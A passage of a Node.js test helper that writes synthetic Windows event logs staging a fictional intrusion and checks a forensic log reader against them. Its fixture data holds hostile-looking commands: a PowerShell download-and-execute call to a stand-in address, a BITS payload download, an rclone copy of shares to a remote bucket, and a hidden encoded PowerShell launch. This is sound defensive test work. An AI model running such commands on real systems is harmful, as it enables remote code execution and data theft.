// Runs the event log reader (docs/evidence/evtx.js) and its maker (evtx.make.js) in Node and prints what
// tests/test_evidence_evtx.py checks, as JSON. Every name, address and command here is made up.
// Usage: node evidence_evtx.js <repo> <folder to write the made-up logs to> [--write]
//        --write puts tests/data/evtx/types.evtx there again, after a change to the maker or to typesLog().
const path = require("path"), fs = require("fs");
const [root, folder, flag] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.join(root, "docs", "evidence", "evtx.js"));
require(path.join(root, "docs", "evidence", "evtx.make.js"));
// As the worker gets them: from their own text, with nothing around them.
const reader = new Function("return (" + window.TRAWL_READERS.evtx.toString() + ")()")();
const maker = new Function("return (" + window.TRAWL_MAKERS.evtx.toString() + ")()")();

const T = 1773445260; // 2026-03-13 23:41:00 UTC
const SID = "S-1-5-21-1111111111-2222222222-3333333333-1001";
const AUDIT = "Microsoft-Windows-Security-Auditing";
const hex = (value) => ({ type: "hex64", value }), sid = (value) => ({ type: "sid", value });

// ---- one log with every kind of value and every turn of the XML, which Windows has been asked about:
// tests/data/evtx/types.windows.json is what Get-WinEvent said is in it.
function typesLog() {
  const every = { Text: "caf\u00e9 \u4e2d\u6587 \ud83d\ude00 <tag> & \"more\"", Empty: "", Ansi: { type: "ansi", value: "plain ansi" }, Int8: { type: "int8", value: -5 }, UInt8: { type: "uint8", value: 200 },
    Int16: { type: "int16", value: -1234 }, UInt16: { type: "uint16", value: 65535 }, Int32: -100000, UInt32: 4000000000, Int64: { type: "int64", value: -9007199254740993n }, UInt64: 18446744073709551615n,
    Float: { type: "float", value: 1.5 }, Float2: { type: "float", value: 0.1 }, Float3: { type: "float", value: 123456789 }, Double: 3.141592653589793, Double2: { type: "double", value: 1e21 },
    Double3: { type: "double", value: -0.000001234 }, Double4: { type: "double", value: 100 }, Yes: true, No: false, Bytes: new Uint8Array([0, 1, 0x7f, 0x80, 0xff]),
    Guid: { type: "guid", value: "{01234567-89ab-cdef-0123-456789abcdef}" }, Size: { type: "size", value: 0x7ffe0000 }, Size2: { type: "size", value: 0x1234567890n },
    File: { type: "filetime", value: T + 0.5 }, File0: { type: "filetime", value: 0n }, System: { type: "systemtime", value: T + 0.25 }, Sid: sid("S-1-5-21-1111111111-2222222222-3333333333-500"),
    Hex32: { type: "hex32", value: 0xc000006d }, Hex32b: { type: "hex32", value: 0 }, Hex64: hex(0x3e7), Hex64b: hex(0xfedcba9876543210n), Nothing: null,
    Texts: ["one", "two", "", "four"], NoTexts: [], Numbers: { type: "uint16", value: [1, 2, 3] }, Hexes: { type: "hex32", value: [16, 255] },
    Guids: { type: "guid", value: ["{01234567-89ab-cdef-0123-456789abcdef}", "{00000000-0000-0000-0000-000000000001}"] }, Bools: { type: "bool", value: [true, false] },
    Times: { type: "filetime", value: [T, T + 1] }, Int64s: { type: "int64", value: [-1, 5] }, Doubles: { type: "double", value: [1.5, 2.25] }, Ansis: { type: "ansi", value: ["a", "bc"] },
    Sizes: { type: "size", value: [1, 2] }, SystemTimes: { type: "systemtime", value: [T, T + 86400] }, Bytes8: { type: "uint8", value: [1, 2, 255] } };
  const events = [
    { id: 9000, t: T + 0.1234567, provider: "Made-Up-Types", guid: "{54849625-5478-4994-a5ba-3e3b0328c30d}", level: 2, version: 3, task: 7, opcode: 1, keywords: 0x8020000000000000n, pid: 1234, tid: 5678, sid: SID, data: every },
    { id: 9001, t: T + 1, provider: "Made-Up-Program", qualifiers: 0, data: ["Available", "None", "\tHostApplication=powershell.exe -nop\r\n\tEngineVersion=5.1"] },
    { id: 9002, t: T + 2, provider: "Made-Up-Program", data: [], binary: [1, 2, 0xab, 0xff] },
    { id: 9003, t: T + 3, provider: "Made-Up-Program", data: ["only <one> & \"quoted\" 'text'", ""], binary: [0] },
    { id: 9004, t: T + 4, provider: "Made-Up-Program", data: [] },
    { id: 9005, t: T + 5, provider: "Made-Up-Types", data: {} },
    { id: 9006, t: T + 6, provider: "Made-Up-Types", user: "Nothing", data: {} },
    { id: 9007, t: T + 7, provider: "Made-Up-Types", user: "EventXML", xmlns: "Event_NS", data: { User: "FS01\\j.example", SessionID: 2, Address: "203.0.113.7", Left: "" } },
    // attributes, values that are not there, text from the template with references in it, elements inside elements
    { id: 9008, t: T + 8, provider: "Made-Up-Xml", xml: ["UserData", {}, ["Thing", { xmlns: "urn:made-up", kind: "R&D <b> \"q\" 'a'", when: { type: "filetime", value: T },
      gone: { type: "string", value: null, optional: true }, empty: { type: "string", value: null }, both: [{ type: "uint32", value: 1 }, "=a;b", " & c"] },
    { type: "uint32", value: 5 }, " said:\t& more\r\n", ["Inner", { id: { type: "uint16", value: 7 } }], ["Leaf", {}, "leaf text"], ["Opt", {}, { type: "string", value: null, optional: true }],
    ["Opt2", {}, { type: "string", value: "here", optional: true }], ["Gone", {}, { type: "string", value: null, optional: true }, " and text"], ["Norm", {}, { type: "string", value: null }],
    ["Deep", {}, ["Deeper", { a: "1" }, ["Deepest", {}, { type: "hex32", value: 255 }]]]]] },
    { id: 9009, t: T + 9, provider: "Made-Up-Xml", plain: true, xml: ["EventData", {}, ["Data", { Name: "Plain" }, "no template & no values"], ["Data", {}, "second"]] },
    { id: 9010, t: T + 10, provider: "Made-Up-Xml", xml: ["EventData", { Name: "Named" }, ["Data", { Name: "A" }, "from the template"], ["Data", { Name: "B" }, { type: "string", value: "from a value" }],
      ["Data", { Name: [{ type: "uint32", value: 3 }, "N"] }, "x"]] },
    { id: 9011, t: T + 11, provider: "Made-Up-Xml", xml: ["DebugData", {}, ["Message", {}, { type: "string", value: "another part" }]] },
    { id: 9012, t: T + 12, provider: "Made-Up-Xml", plain: true, xml: ["UserData", {}, ["Thing", { a: "1" }, ["Leaf", {}, "x<y"], ["Empty", {}]]] },
  ];
  // and each kind of value by itself, so that one Windows writes differently shows by itself
  Object.keys(every).forEach((k, i) => events.push({ id: 9100 + i, t: T + 100 + i, provider: "Made-Up-One", data: { [k]: every[k] } }));
  return { channel: "Application", computer: "PC01.example.test", events };
}

// ---- the logs an investigator asks about, with the events the reader's table has rows for
const subject = { SubjectUserSid: sid(SID), SubjectUserName: "j.example", SubjectDomainName: "FS01", SubjectLogonId: hex(0x8dcdc) };
const system = { SubjectUserSid: sid("S-1-5-18"), SubjectUserName: "FS01$", SubjectDomainName: "EXAMPLE", SubjectLogonId: hex(0x3e7) };
function logon(type, name, more) {
  return { id: 4624, provider: AUDIT, level: 0, version: 2, data: { ...system, TargetUserSid: sid(SID), TargetUserName: name, TargetDomainName: "FS01", TargetLogonId: hex(0x9a001), LogonType: type,
    LogonProcessName: "User32 ", AuthenticationPackageName: "Negotiate", WorkstationName: "-", LogonGuid: { type: "guid", value: "{00000000-0000-0000-0000-000000000000}" }, TransmittedServices: "-",
    LmPackageName: "-", KeyLength: 0, ProcessId: hex(0x44c), ProcessName: "C:\\Windows\\System32\\svchost.exe", IpAddress: "-", IpPort: "-", ImpersonationLevel: "%%1833", RestrictedAdminMode: "-",
    TargetOutboundUserName: "-", TargetOutboundDomainName: "-", VirtualAccount: "%%1843", TargetLinkedLogonId: hex(0), ElevatedToken: "%%1843", ...more } };
}
const task = (run, rest) => "<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\"><Actions Context=\"Author\"><Exec><Command>" + run + "</Command>" + (rest ? "<Arguments>" + rest + "</Arguments>" : "") + "</Exec></Actions></Task>";
const LOGS = {
  "Security.evtx": { channel: "Security", events: [
    logon(10, "j.example", { IpAddress: "203.0.113.7", IpPort: "51012", WorkstationName: "WKS-7", ElevatedToken: "%%1842" }),
    logon(2, "j.example", { IpAddress: "127.0.0.1", WorkstationName: "FS01" }),
    logon(3, "j.example", { IpAddress: "::ffff:198.51.100.20", TargetDomainName: "EXAMPLE" }),
    logon(7, "j.example"), logon(11, "j.example"), logon(4, "svc_backup"), logon(9, "j.example"), logon(42, "j.example"),
    logon(5, "j.example"), logon(0, "j.example"), logon(3, "FS01$"), logon(2, "DWM-1"), logon(2, "UMFD-0"), logon(3, "j.example", { TargetUserSid: sid("S-1-5-18") }), // none of these is a person signing in
    { id: 4625, provider: AUDIT, level: 0, data: { ...system, TargetUserSid: sid("S-1-0-0"), TargetUserName: "administrator", TargetDomainName: "FS01", Status: { type: "hex32", value: 0xc000006d },
      FailureReason: "%%2313", SubStatus: { type: "hex32", value: 0xc000006a }, LogonType: 3, LogonProcessName: "NtLmSsp ", AuthenticationPackageName: "NTLM", WorkstationName: "KALI", IpAddress: "203.0.113.7", IpPort: "40122" } },
    { id: 4625, provider: AUDIT, level: 0, data: { ...system, TargetUserName: "guest", TargetDomainName: "", Status: { type: "hex32", value: 0xc0000234 }, SubStatus: { type: "hex32", value: 0 }, LogonType: 10, WorkstationName: "-", IpAddress: "203.0.113.7" } },
    { id: 4648, provider: AUDIT, level: 0, data: { ...subject, LogonGuid: { type: "guid", value: "{00000000-0000-0000-0000-000000000000}" }, TargetUserName: "svc_backup", TargetDomainName: "EXAMPLE",
      TargetLogonGuid: { type: "guid", value: "{00000000-0000-0000-0000-000000000000}" }, TargetServerName: "FS02.example.test", TargetInfo: "FS02.example.test", ProcessId: hex(0x1a2c), ProcessName: "C:\\Windows\\System32\\mstsc.exe", IpAddress: "-", IpPort: "-" } },
    { id: 4720, provider: AUDIT, level: 0, data: { TargetUserName: "helpdesk2", TargetDomainName: "FS01", TargetSid: sid("S-1-5-21-1111111111-2222222222-3333333333-1105"), ...subject, PrivilegeList: "-", SamAccountName: "helpdesk2" } },
    { id: 4722, provider: AUDIT, level: 0, data: { TargetUserName: "helpdesk2", TargetDomainName: "FS01", TargetSid: sid("S-1-5-21-1111111111-2222222222-3333333333-1105"), ...subject } },
    { id: 4724, provider: AUDIT, level: 0, data: { TargetUserName: "Administrator", TargetDomainName: "FS01", TargetSid: sid("S-1-5-21-1111111111-2222222222-3333333333-500"), ...subject } },
    { id: 4726, provider: AUDIT, level: 0, data: { TargetUserName: "helpdesk2", TargetDomainName: "FS01", TargetSid: sid("S-1-5-21-1111111111-2222222222-3333333333-1105"), ...subject, PrivilegeList: "-" } },
    { id: 4732, provider: AUDIT, level: 0, data: { MemberName: "-", MemberSid: sid("S-1-5-21-1111111111-2222222222-3333333333-1105"), TargetUserName: "Administrators", TargetDomainName: "Builtin", TargetSid: sid("S-1-5-32-544"), ...subject, PrivilegeList: "-" } },
    { id: 4728, provider: AUDIT, level: 0, data: { MemberName: "CN=helpdesk2,CN=Users,DC=example,DC=test", MemberSid: sid("S-1-5-21-1111111111-2222222222-3333333333-1105"), TargetUserName: "Domain Admins", TargetDomainName: "EXAMPLE", TargetSid: sid("S-1-5-21-1111111111-2222222222-3333333333-512"), ...subject, PrivilegeList: "-" } },
    { id: 4756, provider: AUDIT, level: 0, data: { MemberName: "CN=helpdesk2,CN=Users,DC=example,DC=test", MemberSid: sid("S-1-5-21-1111111111-2222222222-3333333333-1105"), TargetUserName: "Enterprise Admins", TargetDomainName: "EXAMPLE", TargetSid: sid("S-1-5-21-1111111111-2222222222-3333333333-519"), ...subject, PrivilegeList: "-" } },
    { id: 4688, provider: AUDIT, level: 0, version: 2, data: { ...subject, NewProcessId: hex(0x2bc), NewProcessName: "C:\\Users\\Public\\rclone.exe", TokenElevationType: "%%1937", ProcessId: hex(0xe74),
      CommandLine: "rclone.exe copy D:\\Shares remote:bucket --config C:\\Users\\Public\\rclone.conf", TargetUserSid: sid("S-1-0-0"), TargetUserName: "-", TargetDomainName: "-", TargetLogonId: hex(0), ParentProcessName: "C:\\Windows\\System32\\cmd.exe", MandatoryLabel: sid("S-1-16-12288") } },
    { id: 4688, provider: AUDIT, level: 0, version: 2, data: { ...system, NewProcessId: hex(0x2c0), NewProcessName: "C:\\Windows\\System32\\whoami.exe", TokenElevationType: "%%1936", ProcessId: hex(0xe74), CommandLine: "",
      TargetUserSid: sid(SID), TargetUserName: "svc_backup", TargetDomainName: "EXAMPLE", TargetLogonId: hex(0x9a001) } },
    { id: 4698, provider: AUDIT, level: 0, data: { ...subject, TaskName: "\\Updater", TaskContent: task("C:\\ProgramData\\update.exe", "-k &quot;quiet&quot; &amp; exit") } },
    { id: 4702, provider: AUDIT, level: 0, data: { ...subject, TaskName: "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", TaskContentNew: task("%windir%\\system32\\defrag.exe") } },
    { id: 4697, provider: AUDIT, level: 0, data: { ...subject, ServiceName: "PSEXESVC", ServiceFileName: "%SystemRoot%\\PSEXESVC.exe -accepteula", ServiceType: { type: "hex32", value: 0x10 }, ServiceStartType: 3, ServiceAccount: "LocalSystem" } },
    { id: 5140, provider: AUDIT, level: 0, version: 1, data: { ...subject, ObjectType: "File", IpAddress: "203.0.113.7", IpPort: "49212", ShareName: "\\\\*\\C$", ShareLocalPath: "\\??\\C:\\", AccessMask: { type: "hex32", value: 1 }, AccessList: "%%4416" } },
    { id: 1102, provider: "Microsoft-Windows-Eventlog", user: "LogFileCleared", xmlns: "http://manifests.microsoft.com/win/2004/08/windows/eventlog", data: { SubjectUserSid: sid(SID), SubjectUserName: "j.example", SubjectDomainName: "FS01", SubjectLogonId: hex(0x8dcdc) } },
    { id: 4672, provider: AUDIT, level: 0, data: { ...subject, PrivilegeList: "SeDebugPrivilege" } }, // counted, but not a line on the time line
  ] },
  "System.evtx": { channel: "System", events: [
    { id: 7045, provider: "Service Control Manager", sid: SID, qualifiers: 16384, data: { ServiceName: "PSEXESVC", ImagePath: "%SystemRoot%\\PSEXESVC.exe", ServiceType: "user mode service", StartType: "demand start", AccountName: "LocalSystem" } },
    { id: 7045, provider: "Service Control Manager", sid: "S-1-5-18", data: { ServiceName: "Updater", ImagePath: "\"C:\\Program Files\\Updater\\up.exe\" /service --quiet", ServiceType: "user mode service", StartType: "auto start", AccountName: "LocalSystem" } },
    { id: 104, provider: "Microsoft-Windows-Eventlog", user: "LogFileCleared", xmlns: "http://manifests.microsoft.com/win/2004/08/windows/eventlog", data: { SubjectUserName: "j.example", SubjectDomainName: "FS01", Channel: "Application", BackupPath: "" } },
    { id: 6005, provider: "EventLog", qualifiers: 32768, data: [], binary: [0xe8, 7, 3, 0] },
    { id: 6006, provider: "EventLog", qualifiers: 32768, data: [], binary: [0xe8, 7, 3, 0] },
    { id: 1074, provider: "User32", sid: SID, qualifiers: 32768, data: { param1: "C:\\Windows\\system32\\shutdown.exe (FS01)", param2: "FS01", param3: "No title for this reason could be found", param4: "0x800000ff", param5: "restart", param6: "back in five", param7: "FS01\\j.example" } },
    { id: 12, provider: "Microsoft-Windows-Kernel-General", data: { MajorVersion: 10, MinorVersion: 0, BuildVersion: 20348, QfeVersion: 2340, ServiceVersion: 0, BootMode: 0, StartTime: { type: "filetime", value: T } } },
    { id: 13, provider: "Microsoft-Windows-Kernel-General", data: { StopTime: { type: "filetime", value: T } } },
    { id: 12, provider: "Made-Up-Driver", data: ["a number that means something else here"] }, // the same number from another program
    { id: 7036, provider: "Service Control Manager", qualifiers: 16384, data: { param1: "Windows Defender Antivirus Service", param2: "stopped" }, binary: [1] },
    { id: 7036, provider: "Service Control Manager", data: { param1: "Windows Firewall", param2: "stopped" } },
    { id: 7036, provider: "Service Control Manager", data: { param1: "Windows Defender Antivirus Service", param2: "running" } },
    { id: 7036, provider: "Service Control Manager", data: { param1: "Print Spooler", param2: "stopped" } },
  ] },
  "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx": { channel: "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational", events: [
    ...[[21, 3, "203.0.113.7"], [22, 3, "203.0.113.7"], [24, 3, "203.0.113.7"], [25, 3, "198.51.100.20"], [23, 3, ""], [21, 1, "LOCAL"], [22, 1, "LOCAL"], [23, 1, ""], [23, 9, ""]].map(([id, n, from]) => ({ id,
      provider: "Microsoft-Windows-TerminalServices-LocalSessionManager", sid: "S-1-5-18", user: "EventXML", xmlns: "Event_NS", data: from ? { User: "FS01\\j.example", SessionID: n, Address: from } : { User: "FS01\\j.example", SessionID: n } })),
  ] },
  "Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx": { channel: "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational", events: [
    { id: 1149, provider: "Microsoft-Windows-TerminalServices-RemoteConnectionManager", user: "EventXML", xmlns: "Event_NS", data: { Param1: "j.example", Param2: "FS01", Param3: "203.0.113.7" } },
    { id: 261, provider: "Microsoft-Windows-TerminalServices-RemoteConnectionManager", user: "EventXML", xmlns: "Event_NS", data: { listenerName: "RDP-Tcp" } },
  ] },
  "Microsoft-Windows-TerminalServices-RDPClient%4Operational.evtx": { channel: "Microsoft-Windows-TerminalServices-RDPClient/Operational", events: [
    { id: 1024, provider: "Microsoft-Windows-TerminalServices-ClientActiveXCore", sid: SID, data: { Name: "Server Name", Value: "FS02.example.test", CustomLevel: "Info" } },
    { id: 1102, provider: "Microsoft-Windows-TerminalServices-ClientActiveXCore", sid: SID, data: { Name: "Server Address", Value: "198.51.100.30", CustomLevel: "Info" } },
  ] },
  "Microsoft-Windows-PowerShell%4Operational.evtx": { channel: "Microsoft-Windows-PowerShell/Operational", events: [
    { id: 4104, provider: "Microsoft-Windows-PowerShell", level: 5, sid: SID, data: { MessageNumber: 1, MessageTotal: 1, ScriptBlockText: "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\r\n\r\n   # then\twait", ScriptBlockId: "11111111-aaaa-4bbb-8ccc-000000000001", Path: "" } },
    { id: 4104, provider: "Microsoft-Windows-PowerShell", level: 3, sid: SID, data: { MessageNumber: 2, MessageTotal: 3, ScriptBlockText: "second;", ScriptBlockId: "11111111-aaaa-4bbb-8ccc-000000000002", Path: "C:\\Users\\Public\\run.ps1" } },
    { id: 4104, provider: "Microsoft-Windows-PowerShell", level: 3, sid: SID, data: { MessageNumber: 1, MessageTotal: 3, ScriptBlockText: "first;", ScriptBlockId: "11111111-aaaa-4bbb-8ccc-000000000002", Path: "C:\\Users\\Public\\run.ps1" } },
    { id: 4104, provider: "Microsoft-Windows-PowerShell", level: 3, sid: SID, data: { MessageNumber: 3, MessageTotal: 3, ScriptBlockText: "third", ScriptBlockId: "11111111-aaaa-4bbb-8ccc-000000000002", Path: "C:\\Users\\Public\\run.ps1" } },
    { id: 4104, provider: "Microsoft-Windows-PowerShell", level: 5, sid: SID, data: { MessageNumber: 1, MessageTotal: 2, ScriptBlockText: "x".repeat(5000), ScriptBlockId: "11111111-aaaa-4bbb-8ccc-000000000003", Path: "" } }, // its second part is not in the log
    { id: 4103, provider: "Microsoft-Windows-PowerShell", sid: SID, data: { ContextInfo: "not a script block", Payload: "" } },
  ] },
  "Windows PowerShell.evtx": { channel: "Windows PowerShell", events: [
    ...["Registry", "Alias", "Environment"].map((part, i) => ({ id: 600, provider: "PowerShell", data: [part, "Started", "\tProviderName=" + part + "\r\n\tNewProviderState=Started\r\n\r\n\tSequenceNumber=" + (1 + i * 2) + "\r\n\r\n\tHostName=ConsoleHost\r\n\tHostVersion=5.1.20348.1\r\n\tHostId=22222222-aaaa-4bbb-8ccc-000000000001\r\n\tHostApplication=powershell.exe -nop -w hidden -enc SQBFAFgA\r\n\tEngineVersion=\r\n\tRunspaceId=\r\n\tPipelineId=\r\n\tCommandName=\r\n\tCommandType=\r\n\tScriptName=\r\n\tCommandPath=\r\n\tCommandLine="] })),
    { id: 400, provider: "PowerShell", data: ["Available", "None", "\tNewEngineState=Available\r\n\tPreviousEngineState=None\r\n\r\n\tSequenceNumber=13\r\n\r\n\tHostName=ConsoleHost\r\n\tHostVersion=5.1.20348.1\r\n\tHostId=22222222-aaaa-4bbb-8ccc-000000000001\r\n\tHostApplication=powershell.exe -nop -w hidden -enc SQBFAFgA\r\n\tEngineVersion=2.0\r\n\tRunspaceId=33333333-aaaa-4bbb-8ccc-000000000001\r\n\tPipelineId=\r\n\tCommandName=\r\n\tCommandType=\r\n\tScriptName=\r\n\tCommandPath=\r\n\tCommandLine="] },
    { id: 600, provider: "PowerShell", data: ["Variable", "Started", "\tProviderName=Variable\r\n\tNewProviderState=Started\r\n\r\n\tSequenceNumber=11\r\n\r\n\tHostName=ConsoleHost\r\n\tHostVersion=5.1.20348.1\r\n\tHostId=22222222-aaaa-4bbb-8ccc-000000000001\r\n\tHostApplication=powershell.exe -nop -w hidden -enc SQBFAFgA\r\n\tEngineVersion=5.1"] },
    ...["Registry", "Alias"].map((part) => ({ id: 600, provider: "PowerShell", data: [part, "Started", "\tProviderName=" + part + "\r\n\tHostName=ServerRemoteHost\r\n\tHostVersion=1.0.0.0\r\n\tHostId=22222222-aaaa-4bbb-8ccc-000000000002\r\n\tHostApplication=C:\\Windows\\system32\\wsmprovhost.exe -Embedding\r\n\tEngineVersion="] })), // this one's 400 is not in the log
    { id: 403, provider: "PowerShell", data: ["Stopped", "Available", "\tHostApplication=powershell.exe"] },
  ] },
  "Microsoft-Windows-Windows Defender%4Operational.evtx": { channel: "Microsoft-Windows-Windows Defender/Operational", events: [
    { id: 1116, provider: "Microsoft-Windows-Windows Defender", level: 3, data: { "Product Name": "Microsoft Defender Antivirus", "Threat Name": "HackTool:Win32/Mimikatz.D", "Severity Name": "High", "Category Name": "Tool",
      "Detection User": "FS01\\j.example", "Process Name": "C:\\Windows\\explorer.exe", Path: "file:_C:\\Users\\Public\\mimikatz.exe; process:_pid:4012,ProcessStart:133548000000000000", "Action Name": "Not Applicable" } },
    { id: 1117, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Threat Name": "HackTool:Win32/Mimikatz.D", "Severity Name": "High", "Category Name": "Tool",
      "Detection User": "FS01\\j.example", Path: "containerfile:_C:\\Users\\Public\\tools.zip; file:_C:\\Users\\Public\\tools.zip->mimikatz.exe", "Action Name": "Quarantine" } },
    { id: 5001, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Product Version": "4.18.24010.12" } },
    { id: 5010, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Product Version": "4.18.24010.12" } },
    { id: 5012, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Product Version": "4.18.24010.12" } },
    { id: 5007, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Old Value": "", "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Public = 0x0" } },
    { id: 5007, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Old Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Extensions\\.ps1 = 0x0", "New Value": "" } },
    { id: 5007, provider: "Microsoft-Windows-Windows Defender", data: { "Product Name": "Microsoft Defender Antivirus", "Old Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Spynet\\SpyNetReporting = 0x2", "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Spynet\\SpyNetReporting = 0x0" } },
  ] },
  "Microsoft-Windows-TaskScheduler%4Operational.evtx": { channel: "Microsoft-Windows-TaskScheduler/Operational", events: [
    { id: 106, provider: "Microsoft-Windows-TaskScheduler", data: { TaskName: "\\Updater", UserContext: "FS01\\j.example" } },
    { id: 200, provider: "Microsoft-Windows-TaskScheduler", data: { TaskName: "\\Updater", ActionName: "C:\\ProgramData\\update.exe", TaskInstanceId: { type: "guid", value: "{44444444-aaaa-4bbb-8ccc-000000000001}" }, EnginePID: 2204 } },
    { id: 102, provider: "Microsoft-Windows-TaskScheduler", data: { TaskName: "\\Updater", UserContext: "FS01\\j.example" } },
  ] },
  "Microsoft-Windows-Bits-Client%4Operational.evtx": { channel: "Microsoft-Windows-Bits-Client/Operational", events: [
    { id: 59, provider: "Microsoft-Windows-Bits-Client", sid: SID, data: { transferId: { type: "guid", value: "{55555555-aaaa-4bbb-8ccc-000000000001}" }, name: "update", Id: { type: "guid", value: "{55555555-aaaa-4bbb-8ccc-000000000002}" },
      url: "http://203.0.113.7/payload.bin", peer: "", fileTime: { type: "filetime", value: T }, fileLength: 18446744073709551615n, bytesTotal: 18446744073709551615n, bytesTransferred: 0n, bytesTransferredFromPeer: 0n } },
    { id: 60, provider: "Microsoft-Windows-Bits-Client", sid: SID, data: { name: "update", url: "http://203.0.113.7/payload.bin" } },
  ] },
  "Microsoft-Windows-Sysmon%4Operational.evtx": { channel: "Microsoft-Windows-Sysmon/Operational", events: [
    { id: 1, provider: "Microsoft-Windows-Sysmon", sid: "S-1-5-18", version: 5, data: { RuleName: "-", UtcTime: "2026-03-13 23:41:00.123", ProcessId: 4012, Image: "C:\\Users\\Public\\rclone.exe", CommandLine: "\"C:\\Users\\Public\\rclone.exe\" copy D:\\Shares remote:bucket",
      CurrentDirectory: "C:\\Users\\Public\\", User: "FS01\\j.example", Hashes: "SHA256=0000000000000000000000000000000000000000000000000000000000000000", ParentImage: "C:\\Windows\\System32\\cmd.exe", ParentCommandLine: "cmd.exe" } },
    { id: 3, provider: "Microsoft-Windows-Sysmon", sid: "S-1-5-18", version: 5, data: { RuleName: "-", ProcessId: 4012, Image: "C:\\Users\\Public\\rclone.exe", User: "FS01\\j.example", Protocol: "tcp", Initiated: true, SourceIp: "10.0.0.5", SourcePort: 50211, DestinationIp: "203.0.113.7", DestinationHostname: "storage.example.test", DestinationPort: 443 } },
    { id: 3, provider: "Microsoft-Windows-Sysmon", sid: "S-1-5-18", version: 5, data: { RuleName: "-", ProcessId: 4, Image: "System", User: "NT AUTHORITY\\SYSTEM", Protocol: "tcp", Initiated: false, SourceIp: "203.0.113.7", SourcePort: 51012, DestinationIp: "10.0.0.5", DestinationHostname: "-", DestinationPort: 3389 } },
    { id: 11, provider: "Microsoft-Windows-Sysmon", sid: "S-1-5-18", version: 2, data: { RuleName: "-", ProcessId: 4012, Image: "C:\\Windows\\System32\\cmd.exe", TargetFilename: "C:\\Users\\Public\\rclone.conf", CreationUtcTime: "2026-03-13 23:40:00.000", User: "FS01\\j.example" } },
    { id: 22, provider: "Microsoft-Windows-Sysmon", sid: "S-1-5-18", version: 5, data: { RuleName: "-", ProcessId: 4012, QueryName: "storage.example.test", QueryStatus: "0", QueryResults: "203.0.113.7;", Image: "C:\\Users\\Public\\rclone.exe", User: "FS01\\j.example" } },
    { id: 5, provider: "Microsoft-Windows-Sysmon", sid: "S-1-5-18", data: { ProcessId: 4012, Image: "C:\\Users\\Public\\rclone.exe" } },
  ] },
};
// Each log's events a minute apart, oldest first.
for (const log of Object.values(LOGS)) { log.computer = "FS01.example.test"; log.events.forEach((e, i) => { e.t = T + i * 60; }); }

// ---- a log of several blocks, with text and whole numbers only
function severalBlocks(count, from, id) {
  const events = [];
  for (let i = 0; i < count; i++) events.push({ id: id || 4688, t: from + i, provider: AUDIT, level: 0, data: { SubjectUserName: "user" + (i % 7), SubjectDomainName: "FS01", NewProcessName: "C:\\Windows\\System32\\prog" + i + ".exe",
    CommandLine: "prog" + i + ".exe " + "x".repeat(i % 97), NewProcessId: hex(0x1000 + i), ParentProcessName: "C:\\Windows\\explorer.exe" } });
  return { channel: "Security", computer: "FS01.example.test", events };
}

// ---- helpers
const everything = (bytes, where) => { const records = []; const result = reader.read(bytes, where, (r) => records.push(r)); return { result, records }; };
// One event as a row: the same things, in the same order, as the Python test gets from Windows.
const row = (r) => [r.record, r.id, r.t, r.frac, r.level, r.provider, r.channel, r.computer, r.sid, r.values];
const same = (a, b) => a.length === b.length && Buffer.compare(Buffer.from(a.buffer, a.byteOffset, a.length), Buffer.from(b.buffer, b.byteOffset, b.length)) === 0;
let seed = 20260313;
const random = (n) => { seed = (Math.imul(seed, 1103515245) + 12345) >>> 0; return n ? (seed >>> 8) % n : seed; };
const noise = (n) => { const out = new Uint8Array(n); for (let i = 0; i < n; i++) out[i] = random(256); return out; };
const out = { read: {} }; // read: every event of every log written to the folder, for Windows to be asked about
fs.mkdirSync(folder, { recursive: true });

// 1. the log Windows was asked about
const fixture = path.join(root, "tests", "data", "evtx", "types.evtx"), types = maker.log(typesLog());
if (flag === "--write") { fs.mkdirSync(path.dirname(fixture), { recursive: true }); fs.writeFileSync(fixture, types); }
const kept = fs.existsSync(fixture) ? new Uint8Array(fs.readFileSync(fixture)) : new Uint8Array(0);
const read = everything(kept, { name: "types.evtx" });
fs.writeFileSync(path.join(folder, "types.evtx"), types);
out.types = { made: same(types, kept), result: { ...read.result, events: read.result.events.length } };
out.read["types.evtx"] = read.records.map(row);
out.typesData = read.records.find((r) => r.id === 9000).data;
// CDATA is text Windows writes its own way, so it is here and not in the log above.
out.cdata = everything(maker.log({ events: [{ id: 1, t: T, provider: "Made-Up-Xml", xml: ["UserData", {}, ["Thing", {}, ["Cd", {}, { cdata: "x < y && z" }], ["Two", {}, "a ", { cdata: "<b>" }, " c"]]] }] }), {}).records[0].values;

// 2. the events the table has rows for
out.logs = {};
for (const [name, spec] of Object.entries(LOGS)) {
  const bytes = maker.log(spec);
  fs.writeFileSync(path.join(folder, name), bytes);
  out.logs[name] = reader.read(bytes, { name });
  out.read[name] = everything(bytes, { name }).records.map(row);
}

// 3. a log of several blocks: whole, and in pieces of any size
const several = maker.log(severalBlocks(1500, T)), whole = JSON.stringify(reader.read(several, { name: "Security.evtx" }));
fs.writeFileSync(path.join(folder, "several.evtx"), several);
out.read["several.evtx"] = everything(several, {}).records.map(row);
out.several = { size: several.length, result: { ...JSON.parse(whole), events: JSON.parse(whole).events.length }, first: JSON.parse(whole).events[0], last: JSON.parse(whole).events[1499] };
out.pieces = {};
